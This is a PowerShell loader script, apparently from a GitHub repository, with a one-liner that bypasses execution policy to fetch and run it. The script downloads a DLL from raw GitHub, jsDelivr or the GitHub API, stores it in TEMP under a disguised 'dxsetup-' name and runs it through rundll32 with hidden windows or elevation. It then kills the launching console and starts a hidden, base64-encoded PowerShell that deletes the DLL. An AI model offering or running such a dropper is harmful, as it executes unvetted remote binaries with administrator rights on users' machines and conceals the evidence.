# OldRust — one-command loader (DLL + rundll32).
#
# Repository layout (branch main):
#   OldRust.ps1
#   OldRust.dll
#
# One-liner:
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='Stop'; $u='https://raw.githubusercontent.com/yappyteam/discord/refs/heads/main/OldRust.ps1'; $p=Join-Path $env:TEMP ('OldRust-' + [guid]::NewGuid().ToString('N') + '.ps1'); try { iwr -UseBasicParsing $u -OutFile $p; & $p } finally { Remove-Item $p -Force -ErrorAction SilentlyContinue }"

[CmdletBinding()]
param(
    [string]$DllUrl='',
    [string]$DllPath='',
    [string]$DllName='OldRust.dll',
    [switch]$KeepConsole,
    [switch]$VerifyOnly
)

$ErrorActionPreference='Stop'
$ProgressPreference='SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12

$Owner='yappyteam'
$Repository='discord'
$Branch='main'
if(-not $DllName){$DllName='OldRust.dll'}
$TempPrefix='dxsetup-'

function Assert-Dll{param($P)$f=gi -LiteralPath $P -EA Stop;if($f.Length -lt 50000){throw "too small: $($f.Length)"};$s=[IO.File]::OpenRead($P);try{$m=New-Object byte[] 2;if($s.Read($m,0,2)-ne 2 -or $m[0]-ne 0x4D -or $m[1]-ne 0x5A){throw 'no MZ'}}finally{$s.Dispose()}}

function Get-GHApi{param($D)$h=@{'User-Agent'='OldRust';'Accept'='application/vnd.github+json';'Cache-Control'='no-cache'};$mu='https://api.github.com/repos/'+$Owner+'/'+$Repository+'/contents/'+$DllName+'?ref='+[Uri]::EscapeDataString($Branch);$m=Invoke-RestMethod -Uri $mu -Headers $h -TimeoutSec 90 -EA Stop;if(-not $m.sha){throw 'no sha'};$bu='https://api.github.com/repos/'+$Owner+'/'+$Repository+'/git/blobs/'+$m.sha;$b=Invoke-RestMethod -Uri $bu -Headers $h -TimeoutSec 90 -EA Stop;if($b.encoding -ne 'base64' -or -not $b.content){throw 'empty'};$bytes=[Convert]::FromBase64String(($b.content -replace '\s',''));if($bytes.Length -lt 50000){throw "small: $($bytes.Length)"};[IO.File]::WriteAllBytes($D,$bytes);Assert-Dll -P $D}

function Get-Remote{param($D)$e=New-Object 'System.Collections.Generic.List[string]';$src=New-Object 'System.Collections.Generic.List[string]';if($DllUrl){$src.Add($DllUrl)}else{$src.Add('https://raw.githubusercontent.com/'+$Owner+'/'+$Repository+'/refs/heads/'+$Branch+'/'+$DllName);$src.Add('https://github.com/'+$Owner+'/'+$Repository+'/raw/refs/heads/'+$Branch+'/'+$DllName);$src.Add('https://cdn.jsdelivr.net/gh/'+$Owner+'/'+$Repository+'@'+$Branch+'/'+$DllName)};foreach($s in $src){for($a=1;$a -le 3;++$a){ri -LiteralPath $D -Force -EA SilentlyContinue;try{iwr -UseBasicParsing -Uri $s -OutFile $D -Headers @{'User-Agent'='OldRust';'Cache-Control'='no-cache'} -TimeoutSec 90 -EA Stop;Assert-Dll -P $D;return $s}catch{$e.Add($s+'['+$a+'/3]: '+$_.Exception.Message);ri -LiteralPath $D -Force -EA SilentlyContinue;if($a -lt 3){Start-Sleep -Seconds (2*$a)}}}};if(-not $DllUrl){try{Get-GHApi -D $D;return 'GitHub API'}catch{$e.Add('API: '+$_.Exception.Message)}};throw (($e|Select -Last 5)-join[Environment]::NewLine)}

function Test-Admin{([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)}

function Detach-Console{try{Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;public static class C{[DllImport("kernel32",SetLastError=true)]public static extern bool FreeConsole();}' -EA SilentlyContinue;[C]::FreeConsole()|Out-Null}catch{}}

function Close-LaunchConsole{try{$s=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue;if(-not $s){return};$p=Get-CimInstance Win32_Process -Filter "ProcessId=$($s.ParentProcessId)" -EA SilentlyContinue;if(-not $p -or $p.Name -ne 'cmd.exe'){return};Start-Process -FilePath "$env:SystemRoot\System32\taskkill.exe" -ArgumentList @('/PID',"$($p.ProcessId)",'/F') -WindowStyle Hidden|Out-Null}catch{}}

function Remove-Stale{$tr=[IO.Path]::GetTempPath();gci -LiteralPath $tr -Filter ($TempPrefix+'*.dll') -File -EA SilentlyContinue|%{ri -LiteralPath $_.FullName -Force -EA SilentlyContinue}}

function Test-Running{foreach($p in @(gps -Name 'rundll32' -EA SilentlyContinue)){try{foreach($m in $p.Modules){if($m.ModuleName -like 'OldRust*.dll' -or $m.ModuleName -like ($TempPrefix+'*.dll')){return $true}}}catch{}};$tr=[IO.Path]::GetTempPath();foreach($p in @($TempPrefix+'*.dll')){foreach($f in @(gci -LiteralPath $tr -Filter $p -File -EA SilentlyContinue)){try{$s=[IO.File]::Open($f.FullName,[IO.FileMode]::Open,[IO.FileAccess]::ReadWrite,[IO.FileShare]::None);$s.Dispose()}catch{return $true}}};return $false}

if(-not $VerifyOnly -and (Test-Running)){Write-Host 'OldRust already running. END to exit.' -ForegroundColor Yellow;if($KeepConsole){Read-Host 'Enter'};exit 1}

Remove-Stale

$tempDll=Join-Path $env:TEMP ($TempPrefix+[Guid]::NewGuid().ToString('N')+'.dll')
$local=''
if($PSScriptRoot){$sr=[IO.Path]::GetFullPath($PSScriptRoot);$tr=[IO.Path]::GetFullPath([IO.Path]::GetTempPath());$inT=($sr.TrimEnd('\') -eq $tr.TrimEnd('\')) -or $sr.TrimEnd('\').StartsWith($tr.TrimEnd('\')+'\',[StringComparison]::OrdinalIgnoreCase);if(-not $inT){foreach($c in @((Join-Path $sr ('build\bin\Release\'+$DllName)),(Join-Path $sr ('build\bin\'+$DllName)),(Join-Path $sr $DllName))){if(Test-Path -LiteralPath $c -PathType Leaf){$local=$c;break}}}}

$source=''
if($DllPath){if(-not(Test-Path -LiteralPath $DllPath -PathType Leaf)){Write-Host "Not found: $DllPath" -ForegroundColor Red;if($KeepConsole){Read-Host 'Enter'};exit 1};Copy-Item -LiteralPath $DllPath -Destination $tempDll -Force;$source='Path: '+$DllPath}
elseif($local -and -not $DllUrl){Copy-Item -LiteralPath $local -Destination $tempDll -Force;$source='local: '+$local}
else{try{Write-Host "Downloading $DllName..." -ForegroundColor DarkGray;$source='URL: '+(Get-Remote -D $tempDll)}catch{ri -LiteralPath $tempDll -Force -EA SilentlyContinue;Write-Host 'Download failed:' -ForegroundColor Red;Write-Host $_.Exception.Message -ForegroundColor Red;if($KeepConsole){Read-Host 'Enter'};exit 1}}

$dl=gi -LiteralPath $tempDll -EA SilentlyContinue
if(-not $dl){ri -LiteralPath $tempDll -Force -EA SilentlyContinue;if($KeepConsole){Read-Host 'Enter'};exit 1}
try{Assert-Dll -P $tempDll}catch{ri -LiteralPath $tempDll -Force -EA SilentlyContinue;Write-Host "Invalid: $($_.Exception.Message)" -ForegroundColor Red;if($KeepConsole){Read-Host 'Enter'};exit 1}

if($VerifyOnly){$h=(Get-FileHash -Algorithm SHA256 -LiteralPath $tempDll).Hash;Write-Host "OK: $source";Write-Host "DLL: $tempDll";Write-Host "Size: $($dl.Length)";Write-Host "SHA256: $h";ri -LiteralPath $tempDll -Force -EA SilentlyContinue;exit 0}

if(-not $KeepConsole){Detach-Console}

$admin=Test-Admin
$arg='"'+$tempDll+'",Run'

try{if($admin){Start-Process -FilePath 'rundll32.exe' -ArgumentList $arg -PassThru -WindowStyle Hidden|Out-Null}else{Start-Process -FilePath 'rundll32.exe' -ArgumentList $arg -Verb RunAs -PassThru|Out-Null}}catch{ri -LiteralPath $tempDll -Force -EA SilentlyContinue;exit 1}

$env:OLDRUST_CLEANUP_DLL=$tempDll
$cleanup=@'
$ErrorActionPreference='SilentlyContinue';$path=$env:OLDRUST_CLEANUP_DLL;if(-not $path){exit 0};$mapped=$false;for($i=0;$i -lt 600;$i++){if(-not(Test-Path -LiteralPath $path)){exit 0};try{$s=[IO.File]::Open($path,[IO.FileMode]::Open,[IO.FileAccess]::ReadWrite,[IO.FileShare]::None);$s.Dispose()}catch{$mapped=$true;break};Start-Sleep -Milliseconds 200};if(-not $mapped){Start-Sleep -Seconds 3};for($i=0;$i -lt 43200;$i++){if(-not(Test-Path -LiteralPath $path)){exit 0};try{ri -LiteralPath $path -Force -EA Stop;exit 0}catch{Start-Sleep -Seconds 2}}
'@
$enc=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cleanup))
try{Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile','-NonInteractive','-WindowStyle','Hidden','-EncodedCommand',$enc) -WindowStyle Hidden|Out-Null}catch{}
ri Env:\OLDRUST_CLEANUP_DLL -EA SilentlyContinue

if(-not $KeepConsole){Close-LaunchConsole}
